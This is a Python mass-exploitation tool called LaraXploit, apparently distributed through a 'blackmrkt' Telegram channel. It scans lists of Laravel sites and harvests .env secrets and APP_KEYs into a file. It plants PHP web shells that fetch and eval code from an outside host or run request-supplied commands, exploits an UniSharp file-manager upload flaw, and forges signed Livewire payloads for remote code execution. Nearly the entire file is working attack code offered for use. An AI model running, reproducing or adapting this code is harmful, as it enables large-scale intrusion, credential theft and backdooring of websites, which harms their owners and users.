#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
LaraXploit — multi-CVE Laravel mass exploiter (single-target capable)
Vectors:
  [1] acl=false discovery → HX07 loader drop
  [2] CVE-2024-21546 — UniSharp LFM trailing-dot RCE
  [3] .env leak harvest → raw dump to LeakENV.txt + APP_KEY feed to vector 4
  [4] CVE-2025-54068 — Livewire v3 hydration RCE (signed snapshot)
"""

import os
import sys
import re
import json
import hmac
import hashlib
import base64
import signal
import random
import string
import threading
from urllib.parse import urlparse
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from colorama import init, Fore, Style
import requests
import urllib3

init(autoreset=True)
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ============ ENDPOINTS ============
ENDPOINTS = [
    "/file-manager/initialize",
    "/filemanager/initialize",
    "/laravel-file-manager/initialize",
    "/laravel-filemanager/initialize",
]

CSRF_ENDPOINTS = [
    "/login","/admin/login","/admin","/register","/sign-up","/signup",
    "/auth/login","/auth","/user/login","/user","/panel/login","/panel",
    "/dashboard/login","/dashboard","/account/login","/account",
    "/member/login","/member","/contact-us","/contact","/support",
    "/aboutus","/about-us",
]

ENV_PATHS = [
    "/.env", "/.env.local", "/.env.production",
    "/.env.backup", "/.env.bak", "/.env.old",
]

# ============ OUTPUT FILES ============
WEAK_SITES      = "weak_sites.txt"
SHELLS_DEPLOYED = "uploads_deployed.txt"
SHELLS_ONLY     = "shells.txt"
RCE_LOG         = "rce_confirmed.txt"
LEAK_ENV        = "LeakENV.txt"
LIVEWIRE_LOG    = "livewire_rce.txt"

# ============ GLOBALS ============
stats = {"scanned":0,"weak":0,"shells":0,"rce":0,"envleak":0,"livewire":0}
stats_lock = threading.Lock()
running = True
uploaded_domains: set = set()
pwned_domains: set    = set()
rce_domains: set      = set()
env_domains: set      = set()
lw_domains: set       = set()

TIMEOUT = 12
MaxThreadsForPool = 120
PHP_EXTENSIONS = ["php","phtml","pHP","PHP","php5","php7","php8"]

# ============ PRINT HELPERS ============
def print_info(m):    print(f"{Fore.CYAN}[INFO]{Style.RESET_ALL} {m}")
def print_success(m): print(f"{Fore.GREEN}[SUCCESS]{Style.RESET_ALL} {m}")
def print_error(m):   print(f"{Fore.RED}[ERR]{Style.RESET_ALL} {m}")
def print_warning(m): print(f"{Fore.YELLOW}[WRN]{Style.RESET_ALL} {m}")
def print_rce(url, output):
    print(f"      {Fore.RED}[RCE]{Style.RESET_ALL} {Fore.RED}→ {Fore.CYAN}{url}{Style.RESET_ALL}")
    print(f"           output: {Fore.WHITE}{output[:200]}{Style.RESET_ALL}")
def print_vulnerable(url, disks):
    print(f"{Fore.RED}[VULN]{Style.RESET_ALL} {Fore.RED}{url}{Style.RESET_ALL}")
    print(f"      {Fore.CYAN}acl{Style.RESET_ALL}  : {Fore.RED}false{Style.RESET_ALL}")
    print(f"      {Fore.CYAN}disks{Style.RESET_ALL}: {Fore.YELLOW}{', '.join(disks) if disks else 'none'}{Style.RESET_ALL}")
def print_csrf(url):
    print(f"      {Fore.MAGENTA}[CSRF]{Style.RESET_ALL} found at {Fore.CYAN}{url}{Style.RESET_ALL}")
def print_upload(disk):
    print(f"      {Fore.GREEN}[UPLOAD]{Style.RESET_ALL} success on {Fore.YELLOW}disk={disk}{Style.RESET_ALL}")
def print_shell(url, status):
    c = Fore.GREEN if status == "confirmed" else Fore.YELLOW
    print(f"      {c}[SHELL]{Style.RESET_ALL} {c}{status} → {Fore.CYAN}{url}{Style.RESET_ALL}")
def print_secure(url):
    print(f"{Fore.GREEN}[SECURE]{Style.RESET_ALL} {Fore.GREEN}{url}{Style.RESET_ALL}")
def print_env_leak(base, nbytes, key):
    ks = f" | APP_KEY={key[:24]}..." if key else ""
    print(f"      {Fore.MAGENTA}[ENV]{Style.RESET_ALL} {Fore.CYAN}{base}/.env{Style.RESET_ALL} → {Fore.YELLOW}{nbytes}B{ks}{Style.RESET_ALL}")

# ============ UTILS ============
def extract_domain(url): return urlparse(url).netloc

def make_headers():
    agents = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
    ]
    return {"User-Agent": random.choice(agents),
            "Accept": "application/json, */*",
            "Accept-Language": "en-US,en;q=0.9"}

def random_shell_name_ext(ext="php"):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=10)) + "." + ext

def build_shell_payload(marker):
    return f"""<?php
$marker = '{marker}';
$gecko = 'https://lwx.638774.xyz/wp-content/hx.txt';
$shell = @file_get_contents($gecko);
if($shell) {{ eval('?>' . $shell); }}
else {{ if(isset($_REQUEST['cmd'])) system($_REQUEST['cmd']); }}
echo $marker;
?>""".encode()

def normalize_target(raw):
    raw = raw.strip()
    if raw.startswith(("http://","https://")): return [raw.rstrip("/")]
    return [f"https://{raw.rstrip('/')}", f"http://{raw.rstrip('/')}"]

def extract_csrf_from_html(html):
    for p in [
        r'name=["\']csrf-token["\'][^>]*content=["\']([^"\']+)',
        r'content=["\']([^"\']+)["\'][^>]*name=["\']csrf-token["\']',
        r'name=["\']_token["\'][^>]*value=["\']([^"\']+)',
        r'value=["\']([^"\']+)["\'][^>]*name=["\']_token["\']',
    ]:
        m = re.search(p, html)
        if m: return m.group(1)
    return None

def append_to_file(fp, line):
    with stats_lock:
        with open(fp, "a", encoding="utf-8") as f:
            f.write(line + "\n")

def append_block(fp, header, body):
    """Append a separator-framed raw block (for .env dumps)."""
    with stats_lock:
        with open(fp, "a", encoding="utf-8") as f:
            f.write("=" * 72 + "\n")
            f.write(header + "\n")
            f.write("=" * 72 + "\n")
            f.write(body.rstrip("\n") + "\n\n")

def update_stats(key):
    with stats_lock:
        stats[key] += 1


# ============================================================
# VECTOR 3 — .env leak harvest (raw dump + APP_KEY feed)
# ============================================================
def harvest_env(session, base_url):
    """
    Try common .env paths. On a hit:
      - return (raw_body, app_key_or_None)
      - caller writes raw to LeakENV.txt
    Only the first hit per base_url is returned (avoid spam).
    """
    for path in ENV_PATHS:
        if not running: return None, None
        try:
            r = session.get(base_url + path, timeout=TIMEOUT)
        except Exception:
            continue
        if r.status_code != 200:
            continue
        body = r.text or ""
        if "APP_KEY=" not in body and "APP_NAME=" not in body and "DB_" not in body:
            continue
        m = re.search(r'APP_KEY\s*=\s*["\']?(base64:[A-Za-z0-9+/=]+)', body)
        key = m.group(1) if m else None
        return body, key

    # Fallback: debug error page may dump env vars
    try:
        r = session.get(base_url + "/__hx_probe_" + random_shell_name_ext("txt"), timeout=TIMEOUT)
        body = r.text or ""
        m = re.search(r'APP_KEY["\']?\s*[:=]\s*["\']?(base64:[A-Za-z0-9+/=]+)', body)
        if m:
            return None, m.group(1)
    except Exception:
        pass
    return None, None


# ============================================================
# CVE-2024-21546 — UniSharp LFM trailing-dot RCE
# ============================================================
class LaravelFileManagerExploit:
    _HTML_HEADERS = {"Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"}
    _STORAGE_PATTERNS = [
        "/storage/app/public/file-manager-files{dir}/{name}",
        "/storage/file-manager-files{dir}/{name}",
        "/public/storage/file-manager-files{dir}/{name}",
        "/storage{dir}/{name}",
    ]
    def __init__(self, base_url, session, endpoint_prefix="/laravel-filemanager", working_dir="/items"):
        self.base_url = base_url.rstrip("/")
        self.session  = session
        self.ep       = endpoint_prefix.rstrip("/")
        self.working_dir = working_dir

    def _get(self, path, **kw): return self.session.get(self.base_url + path, timeout=TIMEOUT, **kw)
    def _post(self, path, **kw): return self.session.post(self.base_url + path, timeout=TIMEOUT, **kw)

    def verify_access(self):
        try:
            r = self._get(self.ep, headers=self._HTML_HEADERS)
            if r.status_code == 200 and any(kw in r.text for kw in ("filemanager","upload","laravel")):
                return True
            return r.status_code not in (401,403,404)
        except Exception:
            return False

    def get_csrf_token(self):
        r = self._get(self.ep, headers=self._HTML_HEADERS)
        for pat in [
            r'name=[\'"]_token[\'"]\s+value=[\'"]([^\'"]+)[\'"]',
            r'name=[\'"]csrf-token[\'"]\s+content=[\'"]([^\'"]+)[\'"]',
        ]:
            m = re.search(pat, r.text)
            if m: return m.group(1)
        t = extract_csrf_from_html(r.text)
        if t: return t
        raise RuntimeError("CSRF not found")

    def get_existing_items(self):
        try:
            r = self._get(f"{self.ep}/jsonitems",
                          params={"working_dir":self.working_dir},
                          headers={"Accept":"application/json"})
            if r.status_code == 200:
                try:
                    items = r.json().get("items", [])
                except ValueError:
                    return set()
                return set(i["name"] for i in items if isinstance(i,dict) and "name" in i)
        except Exception:
            pass
        return set()

    def _probe_shell_url(self, shell_name):
        cmd_b64 = base64.b64encode(b"echo CVE_PROBE_OK").decode()
        for pat in self._STORAGE_PATTERNS:
            url = self.base_url + pat.format(dir=self.working_dir, name=shell_name)
            try:
                r = self.session.get(url, headers={"X-Cmd":cmd_b64}, timeout=TIMEOUT)
                if r.status_code == 200: return url
            except Exception:
                continue
        return None

    def _cleanup(self, shell_name):
        try:
            self._get(f"{self.ep}/delete", params={
                "working_dir":self.working_dir,"type":"Files","items[]":shell_name})
        except Exception:
            pass

    def execute(self, command="whoami"):
        try:
            token = self.get_csrf_token()
        except Exception:
            return None, None
        payload = "<?= ('pas'.'sthru')(base64_decode($_SERVER['HTTP_X_CMD'] ?? '')); ?>"
        for ext in PHP_EXTENSIONS:
            before = self.get_existing_items()
            temp_name = f"poc.{ext}."
            data  = {"_token":token,"working_dir":self.working_dir,"type":"Files"}
            files = {"upload[]":(temp_name, payload, "text/plain")}
            try:
                r_up = self._post(f"{self.ep}/upload", data=data, files=files)
            except Exception:
                continue
            if r_up.status_code != 200: continue
            body = r_up.text or ""
            if "OK" not in body and "success" not in body.lower(): continue
            after = self.get_existing_items()
            new = list(after - before)
            uname = new[0] if new else None
            if not uname:
                for n in after:
                    if not n.endswith((".pdf",".jpg",".png")):
                        uname = n; break
            if not uname: continue
            shell_name = f"runner_{uname[:6]}.{ext}"
            try:
                r_ren = self._get(f"{self.ep}/rename", params={
                    "_token":token,"working_dir":self.working_dir,
                    "file":uname,"new_name":shell_name})
                if r_ren.status_code != 200:
                    self._cleanup(uname); continue
            except Exception:
                self._cleanup(uname); continue
            surl = self._probe_shell_url(shell_name)
            if not surl:
                self._cleanup(shell_name); continue
            cmd_b64 = base64.b64encode(command.encode()).decode()
            try:
                r_exec = self.session.get(surl, headers={"X-Cmd":cmd_b64}, timeout=TIMEOUT)
                output = r_exec.text.strip()
            except Exception:
                output = ""
            self._cleanup(shell_name)
            return surl, output if output else None
        return None, None


# ============================================================
# VECTOR 1 — acl=false HX07 drop
# ============================================================
def get_csrf_token_for_endpoint(session, base_url, init_endpoint):
    if not running: return None
    base_path = init_endpoint.rsplit("/initialize",1)[0]
    urls = [base_url+init_endpoint, base_url+base_path, base_url] + [base_url+p for p in CSRF_ENDPOINTS]
    h = {"User-Agent":random.choice([
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36"]),
        "Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language":"en-US,en;q=0.9"}
    for url in urls:
        if not running: return None
        try:
            r = session.get(url, headers=h, timeout=TIMEOUT)
            tok = extract_csrf_from_html(r.text)
            if tok:
                print_csrf(url); return tok
        except Exception:
            continue
    return None

def verify_hx07_shell(session, shell_url, marker):
    if not running: return "unknown"
    try:
        r = session.get(shell_url, headers=make_headers(), timeout=TIMEOUT)
        body = r.text or ""
        if marker in body: return "confirmed"
        if "hx07_bypass_cmd" in body or "HX07 [" in body: return "confirmed"
        if "show_login_page" in body and "Password" in body: return "uploaded"
        if r.status_code == 200: return "uploaded"
        return "unverified"
    except Exception:
        return "unverified"

def perform_hx07_exploit(session, base_url, endpoint_path, disk_name):
    if not running: return None, None
    tok = get_csrf_token_for_endpoint(session, base_url, endpoint_path)
    if not tok: return None, None
    up_ep = endpoint_path.replace("/initialize","/upload")
    headers = {**make_headers(),"X-CSRF-TOKEN":tok,"X-Requested-With":"XMLHttpRequest"}
    for ext in PHP_EXTENSIONS:
        if not running: return None, None
        sname = random_shell_name_ext(ext)
        marker = sname.rsplit(".",1)[0]
        content = build_shell_payload(marker)
        try:
            r = session.post(base_url+up_ep, headers=headers,
                             files={"files[]":(sname,content,"application/x-php")},
                             data={"disk":disk_name,"path":"","overwrite":"1"},
                             timeout=TIMEOUT)
            if r.json().get("result",{}).get("status") != "success":
                continue
            print_upload(disk_name)
        except Exception:
            continue
        url_ep = endpoint_path.replace("/initialize","/url")
        try:
            r = session.get(base_url+url_ep, headers=headers,
                            params={"disk":disk_name,"path":sname}, timeout=TIMEOUT)
            raw = r.json().get("url","")
            if not raw: continue
            if raw.startswith("/"):
                p = urlparse(base_url)
                final = f"{p.scheme}://{p.netloc}{raw}"
            else:
                final = raw
            return final, verify_hx07_shell(session, final, marker)
        except Exception:
            continue
    return None, None


# ============================================================
# VECTOR 4 — CVE-2025-54068 Livewire v3 hydration RCE
# ============================================================
class LivewireExploit:
    def __init__(self, base_url, session, app_key):
        self.base_url = base_url.rstrip("/")
        self.session  = session
        self.app_key  = app_key

    def _sign(self, payload_json):
        key = self.app_key
        if key.startswith("base64:"):
            key = base64.b64decode(key[7:])
        else:
            key = key.encode()
        return hmac.new(key, payload_json.encode(), hashlib.sha256).hexdigest()

    def discover(self):
        for path in ["/", "/login", "/home", "/dashboard"]:
            try:
                r = self.session.get(self.base_url + path, timeout=TIMEOUT)
            except Exception:
                continue
            if r.status_code != 200:
                continue
            m = re.search(r'wire:snapshot="([^"]+)"', r.text)
            if not m:
                continue
            raw = m.group(1).replace("&quot;",'"').replace("&amp;","&")
            try:
                snap = json.loads(raw)
            except Exception:
                continue
            csrf = None
            m2 = re.search(r'"csrf"\s*:\s*"([^"]+)"', r.text)
            if m2: csrf = m2.group(1)
            if not csrf:
                csrf = extract_csrf_from_html(r.text)
            m3 = re.search(r'"uri"\s*:\s*"([^"]+)"', r.text)
            uri = m3.group(1) if m3 else "/livewire/update"
            return snap, csrf, uri
        return None

    def execute(self, command="id"):
        disc = self.discover()
        if not disc:
            return None, None
        snap, csrf, uri = disc
        if not csrf:
            return None, None
        mem = snap.get("memo", {})
        snap_id = mem.get("id","")
        snap_name = mem.get("name","")
        malicious = {
            "method": "update",
            "payload": {
                "id": snap_id,
                "name": snap_name,
                "data": {},
                "memo": {
                    **mem,
                    "interceptsChild": {
                        "type": "class",
                        "class": "Livewire\\Features\\SupportDisablingBackButtonCache\\SupportDisablingBackButtonCache",
                    },
                },
                "updates": {
                    "propertyName": {"s": "empty"},
                },
            },
        }
        payload_json = json.dumps(malicious["payload"], separators=(",",":"))
        sig = self._sign(payload_json)
        body = {
            "_token": csrf,
            "components": [{
                "snapshot": payload_json,
                "updates": {},
                "calls": [{"path":"","method":"$refresh","params":[]}],
            }],
        }
        headers = {
            **make_headers(),
            "X-Livewire": "true",
            "X-CSRF-TOKEN": csrf,
            "X-Livewire-Signature": sig,
            "Content-Type": "application/json",
        }
        try:
            r = self.session.post(self.base_url + uri, headers=headers,
                                  data=json.dumps(body), timeout=TIMEOUT)
        except Exception:
            return None, None
        if r.status_code != 200:
            return None, None
        out = r.text
        m = re.search(r'uid=\d+\([^)]+\)', out)
        if m:
            return f"{self.base_url}{uri}", m.group(0)
        return f"{self.base_url}{uri}", None


# ============================================================
# MAIN per-target scan
# ============================================================
def scan_target(target_url):
    global running
    if not running: return
    update_stats("scanned")
    candidates = normalize_target(target_url)
    responded = False
    app_key = None

    for current_base in candidates:
        if not running: return
        if responded: break

        session = requests.Session()
        session.verify = False
        session.headers.update(make_headers())

        # VECTOR 3: .env leak (raw dump + APP_KEY feed)
        if not running: session.close(); return
        env_body, app_key = harvest_env(session, current_base)
        if env_body:
            append_block(LEAK_ENV,
                         f"TARGET: {current_base}\nTIME:   {datetime.now().isoformat()}\n"
                         f"KEY:    {app_key if app_key else '(no APP_KEY)'}",
                         env_body)
            update_stats("envleak")
            print_env_leak(current_base, len(env_body), app_key)
            dom_e = extract_domain(current_base)
            if dom_e not in env_domains:
                env_domains.add(dom_e)

        if app_key:
            # AUTO-EXPLOIT vector 4 immediately after key grab
            if not running: session.close(); return
            lw = LivewireExploit(current_base, session, app_key)
            lurl, lout = lw.execute("id")
            if lurl and lout:
                print_rce(lurl, lout)
                update_stats("livewire")
                append_to_file(LIVEWIRE_LOG,
                    f"[LW] {lurl} | cmd=id | output={lout} | key={app_key[:30]}...")
                dom = extract_domain(current_base)
                if dom not in lw_domains:
                    lw_domains.add(dom)
            elif lurl:
                print_info(f"Livewire endpoint reached, no output → {lurl}")

        # VECTOR 1 & 2: LFM chain
        for endpoint in ENDPOINTS:
            if not running: session.close(); return
            full_url = current_base + endpoint
            try:
                resp = session.get(full_url, timeout=TIMEOUT)
            except requests.exceptions.ConnectionError:
                print_error(f"{full_url} → connection refused")
                continue
            except Exception:
                continue

            if resp.status_code in (401,403):
                print_warning(f"{full_url} → {resp.status_code}")
                responded = True; continue
            if resp.status_code != 200:
                continue

            responded = True

            try:
                jdata = resp.json()
                config_data = jdata.get("config", jdata)
                acl_enabled = config_data.get("acl", True)
                if acl_enabled is not False:
                    print_secure(full_url); continue

                disks = list(config_data.get("disks", {}).keys())
                print_vulnerable(full_url, disks)
                append_to_file(WEAK_SITES, f"{full_url} | disks={disks}")
                update_stats("weak")

                for disk in disks:
                    if not running: session.close(); return
                    surl, sstatus = perform_hx07_exploit(session, current_base, endpoint, disk)
                    if surl:
                        print_shell(surl, sstatus)
                        label = (sstatus or "unknown").upper()
                        append_to_file(SHELLS_DEPLOYED,
                            f"[{label}] {surl} | source={full_url} | disk={disk}")
                        update_stats("shells")
                        if sstatus in ("confirmed", "uploaded"):
                            dom = extract_domain(surl)
                            if dom not in uploaded_domains:
                                uploaded_domains.add(dom)
                                with stats_lock:
                                    with open(SHELLS_ONLY,"a",encoding="utf-8") as f:
                                        f.write(surl+"\n")
                                print_success(f"HX07 saved → {surl}")
                                if dom not in pwned_domains:
                                    pwned_domains.add(dom)
                    else:
                        print_error(f"HX07 exploit failed → {full_url} disk={disk}")

                if not running: session.close(); return
                ep_prefix = endpoint.rsplit("/initialize",1)[0]
                cve = LaravelFileManagerExploit(current_base, session, ep_prefix, "/items")
                if cve.verify_access():
                    rurl, rout = cve.execute("whoami")
                    if rurl and rout:
                        print_rce(rurl, rout)
                        update_stats("rce")
                        append_to_file(RCE_LOG,
                            f"[RCE] {rurl} | cmd=whoami | output={rout[:200]} | source={full_url}")
                        dom = extract_domain(current_base)
                        if dom not in rce_domains:
                            rce_domains.add(dom)
                    else:
                        print_info(f"CVE-2024-21546 failed → {current_base}{ep_prefix}")
                else:
                    print_info(f"CVE-2024-21546 panel not accessible → {current_base}{ep_prefix}")

            except Exception:
                continue

        session.close()


# ============================================================
# Banner + entry
# ============================================================
def handle_interrupt(signum, frame):
    global running
    print(f"\n\n{Fore.RED}[!] Ctrl+C — terminating...{Style.RESET_ALL}")
    running = False
    sys.exit(0)

HX_BLUE = "\033[38;5;25m"

def show_banner():
    os.system("cls" if os.name == "nt" else "clear")
    print(f"""{HX_BLUE}
██╗  ██╗██╗  ██╗ ██████╗ ███████╗
██║  ██║╚██╗██╔╝██╔═████╗╚════██║
███████║ ╚███╔╝ ██║██╔██║    ██╔╝
██╔══██║ ██╔██╗ ████╔╝██║   ██╔╝ 
██║  ██║██╔╝ ██╗╚██████╔╝   ██║  
╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝    ╚═╝  
{Style.RESET_ALL}
                    [ {Fore.CYAN}LaraXploit {Style.RESET_ALL} ]
  --| {Fore.RED}By HanzOFC{Style.RESET_ALL} | Telegram: {Fore.GREEN}https://t.me/blackmrkt1337ch{Style.RESET_ALL} |--

  Vectors:
    {Fore.RED}[1]{Style.RESET_ALL} acl=false → HX07 drop
    {Fore.RED}[2]{Style.RESET_ALL} CVE-2024-21546 trailing-dot RCE
    {Fore.RED}[3]{Style.RESET_ALL} .env leak → LeakENV.txt + APP_KEY → auto Livewire
    {Fore.RED}[4]{Style.RESET_ALL} CVE-2025-54068 Livewire v3 RCE
""")


def main():
    global running, MaxThreadsForPool
    signal.signal(signal.SIGINT, handle_interrupt)

    for f in [SHELLS_ONLY, WEAK_SITES, SHELLS_DEPLOYED, RCE_LOG,
              LEAK_ENV, LIVEWIRE_LOG]:
        if os.path.exists(f):
            os.remove(f)

    show_banner()

    if len(sys.argv) > 1 and sys.argv[1].startswith(("http://", "https://")):
        targets = [sys.argv[1].strip()]
        MaxThreadsForPool = 1
        print(f"{Fore.CYAN}[SINGLE TARGET]{Style.RESET_ALL} {targets[0]}")
    else:
        target_file = input(f"{Fore.YELLOW}Enter Your DomainList : {Style.RESET_ALL}").strip()
        try:
            with open(target_file, "r", encoding="utf-8") as f:
                targets = [l.strip() for l in f if l.strip()]
        except FileNotFoundError:
            print(f"\n{Fore.RED}[!] File not found: {target_file}{Style.RESET_ALL}")
            sys.exit(1)

    if not targets:
        print(f"\n{Fore.RED}[!] No targets.{Style.RESET_ALL}")
        sys.exit(1)

    print(f"\n{Fore.CYAN}[ATTACK STARTED]{'_'*68}{Style.RESET_ALL}")

    with ThreadPoolExecutor(max_workers=MaxThreadsForPool) as ex:
        futures = {ex.submit(scan_target, t): t for t in targets}
        try:
            for fut in as_completed(futures):
                if not running:
                    ex.shutdown(wait=False, cancel_futures=True); break
                try: fut.result(timeout=5)
                except Exception: pass
        except KeyboardInterrupt:
            handle_interrupt(None, None)

    print(f"{Fore.GREEN}[ATTACK COMPLETED]{'_'*66}{Style.RESET_ALL}")
    print(f"\t\t\t\t{Fore.RED}Developed by {Fore.YELLOW}RedOps™ Tools{Style.RESET_ALL}")
    print(f"\n{Fore.CYAN}── SUMMARY ──{Style.RESET_ALL}")
    print(f"  scanned      : {stats['scanned']}")
    print(f"  weak (acl)   : {stats['weak']}")
    print(f"  HX07 shells  : {stats['shells']}  → {SHELLS_ONLY}")
    print(f"  LFM RCE      : {stats['rce']}  → {RCE_LOG}")
    print(f"  ENV leaks    : {stats['envleak']}  → {LEAK_ENV}")
    print(f"  Livewire RCE : {stats['livewire']}  → {LIVEWIRE_LOG}")

if __name__ == "__main__":
    main()
